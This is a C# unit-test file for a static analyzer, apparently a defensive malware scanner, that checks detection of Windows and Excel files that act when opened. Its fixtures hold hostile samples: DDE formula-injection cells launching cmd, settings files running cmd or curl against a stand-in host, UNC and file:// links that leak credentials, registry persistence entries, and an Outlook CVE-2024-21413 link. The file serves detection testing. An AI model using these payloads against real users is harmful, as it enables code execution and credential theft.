using System.Text;
using NineLives.Core.Models;
using NineLives.Core.Services;
using Xunit;

namespace NineLives.Tests;

/// <summary>Text files that make Windows or Excel do something when they are opened.</summary>
public sealed class WindowsFileTests
{
    private static readonly StaticArtifactAnalyzer Analyzer = new(new IocExtractor());

    /// <summary>A telephone number begins like a formula, and only the first part of such a cell is looked at.</summary>
    [Fact]
    public void LinkFarBehindAPlusSign_IsWhole()
    {
        for (var length = 3_940; length < 4_010; length += 7)
        {
            var formula = $"name,link\nAna,\"=HYPERLINK(\"\"https://sign-in\"\"&\"\".example/a\"\",\"\"Open{new string(' ', length)}\"\")\"\n";
            Assert.Equal("https://sign-in.example/a", Assert.Single(new StaticArtifactAnalyzer(new IocExtractor()).Analyze("a.csv", Encoding.UTF8.GetBytes(formula)).CarvedIocs, i => i.Type == IocType.Url).Value);

            var text = $"name,note\n+61 400,\"Rose & Son {new string('x', length)} https://garden.example/item/account\"\n";
            Assert.Equal("https://garden.example/item/account", Assert.Single(new StaticArtifactAnalyzer(new IocExtractor()).Analyze("a.csv", Encoding.UTF8.GetBytes(text)).CarvedIocs, i => i.Type == IocType.Url).Value);
        }
    }

    /// <summary>Excel opens tables that are a text, and calculates what is in them.</summary>
    [Theory]
    [InlineData("a.slk", "ID;P\nC;X1;Y1;K\"Open\";EHYPERLINK(\"https://sign-in\"&\".example/a\",\"Open\")\nE\n")]
    [InlineData("a.slk", "ID;P\nC;X1;Y1;K\"Open\";EHYPERLINK(\"https://sign-in\"&\".example/a\";;\"Open\")\nE\n")]
    [InlineData("a.csv", "name,link\nAna,\"=HYPERLINK(\"\"https://sign-in\"\"&\"\".example/a\"\",\"\"Open\"\")\"\n")]
    [InlineData("a.csv", "name,link\nAna,\"=A9&HYPERLINK(\"\"https://sign-in\"\"&\"\".example/a\"\")\"\n")]
    [InlineData("a.csv", "name,link\nAna,\"+A9&HYPERLINK(\"\"https://sign-in\"\"&\"\".example/a\"\")\"\n")]
    [InlineData("a.csv", "name,link\nAna,\"=HYPERLINK(\"\"https://sign-in\"\"&\"\".example/a\"\",\"\"Open                                                                       \"\")\"\n")]
    public void FormulaInATable_IsPutTogether(string name, string content) =>
        Assert.Equal("https://sign-in.example/a", Assert.Single(new StaticArtifactAnalyzer(new IocExtractor()).Analyze(name, Encoding.UTF8.GetBytes(content)).CarvedIocs, i => i.Type == IocType.Url).Value);

    [Theory]
    [InlineData("a.slk", "ID;P\nC;X1;Y1;K\"Open\";EHYPERLINK(\"https://sign-in\"&R2C1,\"Open\")\nE\n", ThreatVerdict.Unknown)]
    [InlineData("a.csv", "name,link\nAna,\"=HYPERLINK(\"\"https://sign-in\"\"&B2)\"\n", ThreatVerdict.Unknown)]
    [InlineData("a.csv", "name,link\nAna,https://garden.example/?a=1&b=2\n", ThreatVerdict.Benign)]
    [InlineData("a.csv", "name,note\nAna,\"- Q&A: see \"\"https://garden.example\"\" for details\"\n", ThreatVerdict.Benign)]
    [InlineData("a.csv", "name,note\nAna,@ana Q&A at \"https://garden.example\" today\n", ThreatVerdict.Benign)]
    public void FormulaInATableThatHidesTheSite_IsNoAllClear(string name, string content, ThreatVerdict verdict) =>
        Assert.Equal(verdict, new StaticArtifactAnalyzer(new IocExtractor()).Analyze(name, Encoding.UTF8.GetBytes(content)).Verdict);

    [Theory]
    [InlineData("a.rdp", "full address:s:desk.sign-in.example.net:3389\r\ndrivestoredirect:s:*\r\n", "Remote Desktop Connection", "NL-YARA-024")]
    [InlineData("a.rdp", "alternate full address:s:45.13.7.9\r\nredirectdrives:i:1\r\n", "Remote Desktop Connection", "NL-YARA-024")]
    [InlineData("a.reg", "Windows Registry Editor Version 5.00\r\n\r\n[HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run]\r\n\"a\"=\"C:\\\\Users\\\\a.exe\"\r\n", "Windows Registry File", "NL-YARA-025")]
    [InlineData("a.iqy", "WEB\r\n1\r\nhttps://files.sign-in.example.net/q\r\n", "Excel Query", "NL-YARA-016")]
    [InlineData("a.slk", "ID;P\r\nO;E\r\nC;X1;Y1;K0;EHALT()\r\nE\r\n", "Excel Text Document (SYLK)", "NL-YARA-014")]
    [InlineData("a.csv", "ID;P\r\nC;X1;Y1;K0;Ecmd|'/c calc'!A0\r\nE\r\n", "Excel Text Document (SYLK)", "NL-YARA-020")]
    [InlineData("a.csv", "name,sum\r\nAna,=cmd|'/c calc'!A0\r\n", "Table in a Text File (CSV)", "NL-YARA-020")]
    [InlineData("a.csv", "name;sum\r\nAna;\"@SUM(1+9)*cmd|'/c calc'!A0\"\r\n", "Table in a Text File (CSV)", "NL-YARA-020")]
    [InlineData("a.library-ms", "<libraryDescription><simpleLocation><url>\\\\files.sign-in.example.net\\share</url></simpleLocation></libraryDescription>", "Windows Settings File", "NL-YARA-022")]
    [InlineData("a.library-ms", "<libraryDescription><simpleLocation><url>https://files.sign-in.example.net/dav</url></simpleLocation></libraryDescription>", "Windows Settings File", "NL-YARA-022")]
    [InlineData("a.library-ms", "<libraryDescription><simpleLocation><url>&#92;&#92;files.sign-in.example.net&#92;share</url></simpleLocation></libraryDescription>", "Windows Settings File", "NL-YARA-022")]
    [InlineData("a.settingcontent-ms", "<PCSettings><DeepLink>%windir%\\system32\\c&#109;d.exe /c calc.exe</DeepLink></PCSettings>", "Windows Settings File", "NL-YARA-023")]
    [InlineData("a.reg", "REGEDIT4\n\n[HKEY_CURRENT_USER\\Environment]\n\"UserInitMprLogonScript\"=\"C:\\\\Users\\\\a.cmd\"\n", "Windows Registry File", "NL-YARA-025")]
    [InlineData("a.csv", "note,powershell\rAna,=IF(1=1;cmd|'/c calc'!A0)\r", "Table in a Text File (CSV)", "NL-YARA-020")]
    [InlineData("a.csv", "ID;Product\r\n1;=cmd|'/c calc'!A0\r\n", "Excel Text Document (SYLK)", "NL-YARA-020")]
    [InlineData("a.csv", "name,sum\r\nAna,\"=1+\r\ncmd|'/c calc'!A0\"\r\n", "Table in a Text File (CSV)", "NL-YARA-020")]
    [InlineData("a.xls", "<table><tr><td>=cmd|'/c calc'!A0</td></tr></table>", "Table in a Text File (CSV)", "NL-YARA-020")]
    [InlineData("a.xls", "<html><table><tr><td>=cmd|'/c calc'!A0</td></tr></table></html>", "HTML / Script Document", "NL-YARA-020")]
    [InlineData("a.csv", "{\\rtf1 },=cmd|'/c calc'!A0\r\n", "Table in a Text File (CSV)", "NL-YARA-020")]
    [InlineData("a.wsh", "[ScriptFile]\r\nPath=\\\\files.sign-in.example.net\\a.js\r\n", "Windows Settings File", "NL-YARA-022")]
    [InlineData("a.url", "[InternetShortcut]\r\nURL=\\\\%USERNAME%.files.sign-in.example.net\\a\r\n", "Internet Shortcut", "NL-YARA-022")]
    [InlineData("a.html", "<html><style>@import 'file://files.sign-in.example.net/a.css';</style></html>", "HTML / Script Document", "NL-YARA-022")]
    [InlineData("a.html", "<html><meta http-equiv='refresh' content='0;url=file://files.sign-in.example.net/a'></html>", "HTML / Script Document", "NL-YARA-022")]
    [InlineData("a.m3u", "#EXTM3U\n\\\\files.sign-in.example.net\\share\\a.mp3\n", "Windows Settings File", "NL-YARA-022")]
    [InlineData("a.url", "[InternetShortcut]\r\nURL=file:////files.sign-in.example.net/share/a.exe\r\n", "Internet Shortcut", "NL-YARA-022")]
    [InlineData("a.url", "From: a@b.example\r\nTo: c@d.example\r\nSubject: x\r\n[InternetShortcut]\r\nURL=\\\\files.sign-in.example.net\\a.exe\r\n", "Internet Shortcut", "NL-YARA-022")]
    [InlineData("a.scf", "[Shell]\r\nIconFile=\\\\files.sign-in.example.net@SSL\\share\\a.ico\r\n", "Windows Settings File", "NL-YARA-022")]
    [InlineData("a.settingcontent-ms", "<PCSettings><DeepLink>%windir%\\system32\\cmd.exe /c calc.exe</DeepLink></PCSettings>", "Windows Settings File", "NL-YARA-023")]
    [InlineData("a.settingcontent-ms", "<PCSettings><DeepLink>curl -o a.dat https://files.sign-in.example.net/a</DeepLink></PCSettings>", "Windows Settings File", "NL-YARA-023")]
    [InlineData("a.scf", "[Shell]\r\nCommand=ssh.exe -o ProxyCommand=calc x\r\n", "Windows Settings File", "NL-YARA-023")]
    [InlineData("a.msc", "<MMC_ConsoleFile><String ID=\"1\">javascript:alert(1)</String></MMC_ConsoleFile>", "Windows Settings File", "NL-YARA-023")]
    [InlineData("a.ics", "BEGIN:VCALENDAR\r\nBEGIN:VALARM\r\nATTACH:file://files.sign-in.example.net/share/a.wav\r\nEND:VALARM\r\nEND:VCALENDAR\r\n", "Calendar Invitation", "NL-YARA-022")]
    [InlineData("a.ics", "BEGIN:VCALENDAR\r\nATTACH:\\\\files.sig\r\n n-in.example.net\\share\\a.docx\r\nEND:VCALENDAR\r\n", "Calendar Invitation", "NL-YARA-022")]
    [InlineData("a.html", "<html><a href='search-ms&colon;query=a&amp;crumb=location:x'>Open the invoice</a></html>", "HTML / Script Document", "NL-YARA-026")]
    [InlineData("a.html", "<html><style>body { background: url('file://files.sign-in.example.net/a.png') }</style></html>", "HTML / Script Document", "NL-YARA-022")]
    [InlineData("a.svg", "<svg xmlns='http://www.w3.org/2000/svg' xmlns:l='http://www.w3.org/1999/xlink'><image l:href='file://files.sign-in.example.net/a.png'/></svg>", "SVG Image", "NL-YARA-022")]
    [InlineData("a.xml", "<?xml-stylesheet href='\\\\files.sign-in.example.net\\a.xsl'?><a/>", "Plain Text", "NL-YARA-022")]
    [InlineData("a.html", "<html><a href='search-ms:query=a&crumb=location:x'>Open the invoice</a></html>", "HTML / Script Document", "NL-YARA-026")]
    [InlineData("a.html", "<html><img src='\\\\files.sign-in.example.net\\share\\a.png'></html>", "HTML / Script Document", "NL-YARA-022")]
    [InlineData("a.scf", "[Shell]\r\nIconFile=\"\\\\files.sign-in.example.net\\share\\a.ico\"\r\n", "Windows Settings File", "NL-YARA-022")]
    [InlineData("a.scf", "[Shell]\r\nIconFile=\t\\\\files.sign-in.example.net\\share\\a.ico\r\n", "Windows Settings File", "NL-YARA-022")]
    [InlineData("a.scf", "[Shell]\r\nIconFile=file://files.sign-in.example.net/share/a.ico\r\n", "Windows Settings File", "NL-YARA-022")]
    [InlineData("desktop.ini", "[.ShellClassInfo]\r\nLocalizedResourceName=@\\\\files.sign-in.example.net\\share\\a.dll,-1\r\n", "Windows Settings File", "NL-YARA-022")]
    [InlineData("desktop.ini", "[.ShellClassInfo]\r\nInfoTip=@\\\\files.sign-in.example.net\\share\\a.dll,-1\r\n", "Windows Settings File", "NL-YARA-022")]
    [InlineData("a.reg", "REGEDIT4\n\n[HKEY_CURRENT_USER\\Control Panel\\Desktop]\n\"SCRNSAVE.EXE\"=\"C:\\\\Users\\\\Public\\\\a.scr\"\n", "Windows Registry File", "NL-YARA-025")]
    [InlineData("a.ics", "BEGIN:VCALENDAR\r\nX-ALT-DESC;FMTTYPE=text/html:<html><img src=\"file://files.sign-in.example.net/a.png\"></html>\r\nEND:VCALENDAR\r\n", "Calendar Invitation", "NL-YARA-022")]
    [InlineData("a.ics", "BEGIN:VCALENDAR\r\nX-ALT-DESC;FMTTYPE=text/html:<img src='\\\\\\\\files.sign-in.example.net\\\\share\\\\a.png'>\r\nEND:VCALENDAR\r\n", "Calendar Invitation", "NL-YARA-022")]
    [InlineData("a.ics", "BEGIN:VCALENDAR\r\nATTACH;VALUE=URI: \"file://files.sign-in.example.net/a.wav\"\r\nEND:VCALENDAR\r\n", "Calendar Invitation", "NL-YARA-022")]
    [InlineData("a.xls", "<table><tr><td><img src=\"file://files.sign-in.example.net/a.png\"></td></tr></table>", "Table in a Text File (CSV)", "NL-YARA-022")]
    [InlineData("a.xls", "<!DOCTYPE html>\r\n<table><tr><td><img src=\"file://files.sign-in.example.net/a.png\"></td></tr></table>", "HTML / Script Document", "NL-YARA-022")]
    [InlineData("a.wsf", "<job><script language='JScript' src='\\\\files.sign-in.example.net\\share\\a.js'/></job>", "Windows Script File (XML)", "NL-YARA-022")]
    [InlineData("a.csv", "name,sum\r\nAna,\"=WEBSERVICE(\"\"https://files.sign-in.example.net/\"\"&A1)\"\r\n", "Table in a Text File (CSV)", "NL-YARA-016")]
    [InlineData("a.wsf", "<?xml version='1.0'?><job><script language='VBScript'>CreateObject(&quot;WScript.&#83;hell&quot;)</script></job>", "Windows Script File (XML)", "NL-YARA-003")]
    public void WhatAFileMakesWindowsDo_IsFound(string name, string content, string type, string rule)
    {
        // Windows writes some of them in UTF-16
        Assert.All([Encoding.ASCII, Encoding.Unicode], encoding =>
        {
            var result = Analyzer.Analyze(name, [.. encoding.GetPreamble(), .. encoding.GetBytes(content)]);
            Assert.Equal(type, result.DetectedFileType);
            Assert.Contains(result.MatchedRules, r => r.RuleId == rule);
            Assert.NotEqual(ThreatVerdict.Benign, result.Verdict);
            Assert.NotEmpty(AttackTechniqueMapper.Map([], [result]));
        });
    }

    /// <summary>What another computer shows or a program does was not looked at, and a list of names was.</summary>
    [Theory]
    [InlineData("a.rdp", "full address:s:desk.contoso.com\r\ndrivestoredirect:s:\r\nredirectclipboard:i:1\r\n", ThreatVerdict.Unknown)]
    [InlineData("a.rdp", "full address:s:10.1.2.3\r\ndrivestoredirect:s:*\r\n", ThreatVerdict.Unknown)]
    [InlineData("a.rdp", "screen mode id:i:2\r\n", ThreatVerdict.Unknown)]
    [InlineData("a.reg", "Windows Registry Editor Version 5.00\r\n\r\n[HKEY_CURRENT_USER\\Software\\App]\r\n\"Color\"=dword:00000001\r\n", ThreatVerdict.Benign)]
    [InlineData("a.reg", "Windows Registry Editor Version 5.00\r\n\r\n[HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run]\r\n\"a\"=-\r\n", ThreatVerdict.Benign)]
    [InlineData("a.csv", "name,sum\r\nAna,-12|3\r\nBen,=SUM(A1:A2)\r\n", ThreatVerdict.Benign)]
    [InlineData("a.reg", "REGEDIT4\n\n[HKEY_CURRENT_USER\\Software\\Sessions]\n\"Protocol\"=\"ssh\"\n\"Text\"=\"Volume control\"\n", ThreatVerdict.Benign)]
    [InlineData("desktop.ini", "[.ShellClassInfo]\r\nLocalizedResourceName=@%SystemRoot%\\system32\\shell32.dll,-21787\r\nIconResource=C:\\Program Files\\App\\app.exe,3\r\nIconFile=C:\\App\\app.exe\r\nIconIndex=0\r\n", ThreatVerdict.Benign)]
    [InlineData("a.library-ms", "<libraryDescription><iconReference>imageres.dll,-1002</iconReference></libraryDescription>", ThreatVerdict.Benign)]
    [InlineData("a.reg", "REGEDIT4\n\n[HKEY_LOCAL_MACHINE\\SYSTEM\\Services\\cdrom]\n\"AutoRun\"=dword:00000000\n", ThreatVerdict.Benign)]
    [InlineData("a.ics", "BEGIN:VCALENDAR\r\nDESCRIPTION:Agenda:\\\\n1.Budget.x\\\\n2.Garden\r\nEND:VCALENDAR\r\n", ThreatVerdict.Benign)]
    [InlineData("a.html", "<html><p>Our garden opens in March. Bring gloves, seeds and good shoes.</p><a href='file://files.example.org/a.docx'>Plan</a></html>", ThreatVerdict.Unknown)]
    [InlineData("a.csv", "- Soft | Warm | Order now!,+49 30 | 1234!\r\n", ThreatVerdict.Benign)]
    [InlineData("a.msc", "<MMC_ConsoleFile><String ID='1'>Access control</String></MMC_ConsoleFile>", ThreatVerdict.Benign)]
    [InlineData("a.theme", "[Control Panel\\Desktop]\r\nWallpaper=%SystemRoot%\\a.jpg\r\nSCRNSAVE.EXE=\r\n", ThreatVerdict.Benign)]
    [InlineData("a.theme", "[boot]\r\nSCRNSAVE.EXE=C:\\Users\\a.scr\r\n", ThreatVerdict.Unknown)]
    [InlineData("a.library-ms", "<libraryDescription><simpleLocation><url>https://contoso.sharepoint.com/docs</url></simpleLocation></libraryDescription>", ThreatVerdict.Benign)]
    [InlineData("a.html", "<html><link href='//fonts.googleapis.com/css'><p>Our garden opens in March. Bring gloves, seeds and good shoes.</p><a href='//files.example.org/a'>Plan</a></html>", ThreatVerdict.Benign)]
    [InlineData("a.md", "Start PowerShell and call Get-Help. Use New-Object for .NET types.", ThreatVerdict.Benign)]
    [InlineData("a.scf", "[Shell]\r\nIconFile=\\\\fileserver\\share\\a.ico\r\n", ThreatVerdict.Unknown)]
    [InlineData("a.url", "[InternetShortcut]\r\nURL=file://fileserver.contoso.local/share/a.docx\r\n", ThreatVerdict.Unknown)]
    [InlineData("a.appinstaller", "<AppInstaller Uri='https://apps.contoso.com/a.appinstaller'/>", ThreatVerdict.Unknown)]
    [InlineData("a.reg", "a:3:{s:4:\"name\";s:12:\"pear.php.net\";}", ThreatVerdict.Benign)]
    [InlineData("a.theme", "[Theme]\r\nDisplayName=Garden\r\n", ThreatVerdict.Benign)]
    [InlineData("a.html", "<html><p>Our garden opens in March. Bring gloves, seeds and good shoes.</p><a href='file://fileserver/share/a.docx'>Plan</a></html>", ThreatVerdict.Benign)]
    [InlineData("a.theme", "[Theme]\r\nDisplayName=@%SystemRoot%\\System32\\themeui.dll,-2013\r\n[boot]\r\nSCRNSAVE.EXE=%SystemRoot%\\system32\\ssText3d.scr\r\n", ThreatVerdict.Benign)]
    [InlineData("a.reg", "REGEDIT4\n\n[HKEY_CURRENT_USER\\Control Panel\\Desktop]\n\"SCRNSAVE.EXE\"=\"scrnsave.scr\"\n", ThreatVerdict.Benign)]
    [InlineData("a.msc", "<MMC_ConsoleFile><Icon Index='0' File='C:\\Windows\\system32\\filemgmt.dll'><Image/></Icon></MMC_ConsoleFile>", ThreatVerdict.Benign)]
    [InlineData("a.msc", "<MMC_ConsoleFile><Path>C:\\Users\\Public\\update.dll</Path></MMC_ConsoleFile>", ThreatVerdict.Unknown)]
    [InlineData("a.settingcontent-ms", "<PCSettings><DeepLink>C:\\Users\\Public\\update.exe /mode ,1</DeepLink></PCSettings>", ThreatVerdict.Unknown)]
    [InlineData("a.settingcontent-ms", "<PCSettings><DeepLink>C:\\Users\\Public\\update.cpl</DeepLink></PCSettings>", ThreatVerdict.Unknown)]
    [InlineData("a.odc", "<html><odc:ConnectionString>Data Source=pbiazure://api.powerbi.com;Identity Provider=https://login.microsoftonline.com/common</odc:ConnectionString></html>", ThreatVerdict.Unknown)]
    [InlineData("a.csv", "name;note\r\nAna;\"- open|closed! see list\"\r\n", ThreatVerdict.Benign)]
    [InlineData("a.xls", "<table border=1><tr><td>Name</td><td>Sum</td></tr><tr><td>Ana</td><td>-5|3</td></tr></table>", ThreatVerdict.Benign)]
    [InlineData("a.ics", "BEGIN:VCALENDAR\r\nLOCATION:\\\\files.sign-in.example.net\\share\r\nEND:VCALENDAR\r\n", ThreatVerdict.Unknown)]
    [InlineData("a.ics", "BEGIN:VCALENDAR\r\nDESCRIPTION:The plan is at file://files.sign-in.example.net/plan.docx\r\nEND:VCALENDAR\r\n", ThreatVerdict.Unknown)]
    [InlineData("a.ics", "BEGIN:VCALENDAR\r\nX-ALT-DESC;FMTTYPE=text/html:<html><a href='file://files.sign-in.example.net/plan.docx'>Plan</a></html>\r\nEND:VCALENDAR\r\n", ThreatVerdict.Unknown)]
    [InlineData("desktop.ini", "[.ShellClassInfo]\r\nIconFile=C:\\/Program.Files\\App\\app.ico\r\n", ThreatVerdict.Benign)]
    [InlineData("a.wsf", "<job><script language='JScript' src='https://files.sign-in.example.net/a.js'/></job>", ThreatVerdict.Unknown)]
    [InlineData("a.wsf", "<job><script language='JScript'>WScript.Echo(1);</script></job>", ThreatVerdict.Benign)]
    [InlineData("a.sct", "<!DOCTYPE a [<!ENTITY % b 'c'>%b;]><scriptlet><script>var a = 1;</script></scriptlet>", ThreatVerdict.Unknown)]
    [InlineData("a.txt", "Windows can open search-ms: and ms-msdt: links, and \\\\files.example.org\\share is a share.", ThreatVerdict.Benign)]
    public void OrdinaryFiles_AreNotSuspicious(string name, string content, ThreatVerdict verdict)
    {
        var result = Analyzer.Analyze(name, Encoding.ASCII.GetBytes(content));

        Assert.DoesNotContain(result.MatchedRules, r => r.Severity == "High");
        Assert.True(result.Verdict == verdict, $"{result.Verdict}: {string.Join(" | ", result.Findings)}");
    }

    /// <summary>A parameter in front of the address can be of any length.</summary>
    [Fact]
    public void LongParameterInAnInvitation_DoesNotHideTheAddress() => Assert.Contains(
        Analyzer.Analyze("a.ics", Encoding.ASCII.GetBytes($"BEGIN:VCALENDAR\r\nATTACH;X-A={new string('a', 5000)}:\\\\files.sign-in.example.net\\a.wav\r\nEND:VCALENDAR\r\n")).MatchedRules, r => r.RuleId == "NL-YARA-022");

    /// <summary>The name of a server can have letters that are not in ASCII.</summary>
    [Fact]
    public void ServerWithOtherLetters_IsNamedInFull() => Assert.Contains(
        Analyzer.Analyze("a.url", Encoding.UTF8.GetBytes("[InternetShortcut]\r\nURL=\\\\b\u00FCcher.example\\a\r\n")).MatchedRules, r => r.RuleId == "NL-YARA-022" && r.MatchedIndicators.Contains("\\\\b\u00FCcher.example\\a"));

    /// <summary>Excel opens a page with everything in it by the name of a spreadsheet, whatever its first line is.</summary>
    [Theory]
    [InlineData("From: <Saved by Windows Internet Explorer 11>\r\n")]
    [InlineData("X-Document-Type: Workbook\r\n")]
    public void WebArchiveWithTheNameOfASpreadsheet_IsReadAsOne(string firstLine)
    {
        var page = Convert.ToBase64String(Encoding.ASCII.GetBytes("<html><table><tr><td><img src='file://files.sign-in.example.net/a.png'></td></tr></table></html>"));
        var result = Analyzer.Analyze("a.xls", Encoding.ASCII.GetBytes($"{firstLine}MIME-Version: 1.0\r\nContent-Type: multipart/related; boundary=\"b\"\r\n\r\n--b\r\nContent-Type: text/html\r\nContent-Transfer-Encoding: base64\r\n\r\n{page}\r\n--b--\r\n"));

        Assert.Contains(result.MatchedRules, r => r.RuleId is "NL-YARA-022" or "NL-MAIL-009");
    }

    [Theory]
    [InlineData(@"\\files.sign-in.example.net\share\a", true)]
    [InlineData(@"//files.sign-in.example.net/share/a", true)]
    [InlineData(@"file://files.sign-in.example.net/share/a", true)]
    [InlineData(@"file:///\\files.sign-in.example.net\share\a.rtf!x", true)]
    [InlineData(@"\\45.13.7.9\share", true)]
    [InlineData(@"\\fileserver@80\share", true)]
    [InlineData(@"\\?\UNC\files.sign-in.example.net\share", true)]
    [InlineData(@"\\.\UNC\files.sign-in.example.net\share", true)]
    [InlineData(@"\??\UNC\files.sign-in.example.net\share", true)]
    [InlineData(@"file://%66iles.sign-in.example.net/share", true)]
    [InlineData("fi\tle://files.sign-in.example.net/share", true)]
    [InlineData(@"file:////files.sign-in.example.net/share", true)]
    [InlineData(@"\\contoso.com\dfs", false)]
    [InlineData(@"\\fs01.ad.contoso.com@SSL\dfs", false)]
    [InlineData(@"\\notcontoso.com\dfs", true)]
    [InlineData(@"file:///server/share", false)]
    [InlineData(@"\\2a01-4f8--1.ipv6-literal.net\share", true)]
    [InlineData(@"file://[2a01:4f8::1]/share/a", true)]
    [InlineData(@"file://[::ffff:192.168.1.5]/share/a", false)]
    [InlineData(@"file://[fe80::1]/share/a", false)]
    [InlineData(@"\\fileserver\share", false)]
    [InlineData(@"\\nas.local\share", false)]
    [InlineData(@"\\192.168.1.5\share", false)]
    [InlineData(@"\\172.20.1.5\share", false)]
    [InlineData(@"\\?\C:\Windows", false)]
    [InlineData(@"\\.\pipe\a", false)]
    [InlineData(@"C:\Windows\a.exe", false)]
    [InlineData(@"file:///C:/Windows/a.exe", false)]
    [InlineData(@"file:///C|/Windows/a.exe", false)]
    [InlineData(@"file://localhost/C:/a", false)]
    [InlineData(@"https://files.sign-in.example.net/a", false)]
    [InlineData("", false)]
    public void ShareOutsideTheOrganisation_IsTold(string address, bool isExternal) => Assert.Equal(isExternal, NetworkShare.IsExternal(address, ["contoso.com"]));

    /// <summary>In a page, two slashes in front stand for a site on the web.</summary>
    [Fact]
    public void AddressWithoutAProtocol_IsNoShareInAPage()
    {
        Assert.False(NetworkShare.IsShare("//fonts.googleapis.com/css", isPage: true));
        Assert.True(NetworkShare.IsShare(@"\\files.sign-in.example.net\a", isPage: true));
        Assert.True(NetworkShare.IsShare("//files.sign-in.example.net/a"));
    }

    /// <summary>The organisation says which domains are its own. A recipient in the email could have been made up.</summary>
    [Fact]
    public void OwnServers_AreNothingUnusual()
    {
        static string Verdict(string name, string content, params string[] ownDomains)
        {
            var result = new StaticArtifactAnalyzer(new IocExtractor(), ownDomains: ownDomains).Analyze(name, Encoding.ASCII.GetBytes(content));
            return $"{result.Verdict} {string.Join(' ', result.MatchedRules.Select(r => r.RuleId))}".Trim();
        }

        const string connection = "full address:s:rds01.contoso.com\r\ndrivestoredirect:s:*\r\n";
        Assert.Equal("Suspicious NL-YARA-024", Verdict("a.rdp", connection));
        Assert.Equal("Unknown", Verdict("a.rdp", connection, "contoso.com"));

        static string Mail(string recipient) => $"From: anna@contoso.com\r\nTo: {recipient}\r\nSubject: Minutes\r\nContent-Type: text/html\r\n\r\n<p>Hello, the minutes of the meeting on Monday are on the server as always. Please read them until Friday.</p><a href='file://fs01.contoso.com/minutes.docx'>Minutes</a>";
        Assert.Equal("Suspicious NL-MAIL-009", Verdict("a.eml", Mail("ben@fabrikam.com")));
        Assert.Equal("Unknown", Verdict("a.eml", Mail("ben@contoso.com")));
        Assert.Equal("Benign", Verdict("a.eml", Mail("ben@contoso.com"), "contoso.com"));

        // Another recipient would make the server of an attacker one of them
        Assert.Equal("Suspicious NL-MAIL-009", Verdict("a.eml", Mail("ben@fabrikam.com, x@contoso.com")));

        // A link needs a click. Whether its server is unusual is only known with a list of the own ones.
        const string page = "<html><p>Our garden opens in March. Bring gloves, seeds and good shoes.</p><a href='file://fs01.contoso.com/a.docx'>Plan</a></html>";
        Assert.Equal("Unknown", Verdict("a.html", page));
        Assert.Equal("Benign", Verdict("a.html", page, "contoso.com"));
        Assert.Equal("Suspicious NL-YARA-022", Verdict("a.html", page, "fabrikam.com"));
    }

    /// <summary>Outlook opens such a link without the warning it shows for others (CVE-2024-21413).</summary>
    [Fact]
    public void LinkToAShareInAnEmail_IsFound()
    {
        static StaticArtifactAnalysisResult With(string address) => Analyzer.Analyze("a.eml", Encoding.ASCII.GetBytes(
            $"From: a@b.example\r\nTo: c@d.example\r\nSubject: Plan\r\nMIME-Version: 1.0\r\nContent-Type: text/html\r\n\r\n<p>Hello Ana, the plan for the garden is ready. Please tell me what you think.</p><a href=\"{address}\">Plan</a>"));

        Assert.All([@"file:///\\files.sign-in.example.net\share\a.rtf!x", "&#102;ile://files.sign-in.example.net/share/a", @"\\files.sign-in.example.net\a"], address => Assert.Contains(With(address).MatchedRules, r => r.RuleId == "NL-MAIL-009"));
        Assert.Contains(With("search-ms:query=a&amp;crumb=location:x").MatchedRules, r => r.RuleId == "NL-YARA-026");
        Assert.All([@"\\fileserver\plans\a.docx", "https://contoso.com/plan"], address => Assert.Equal(ThreatVerdict.Benign, With(address).Verdict));
    }
}
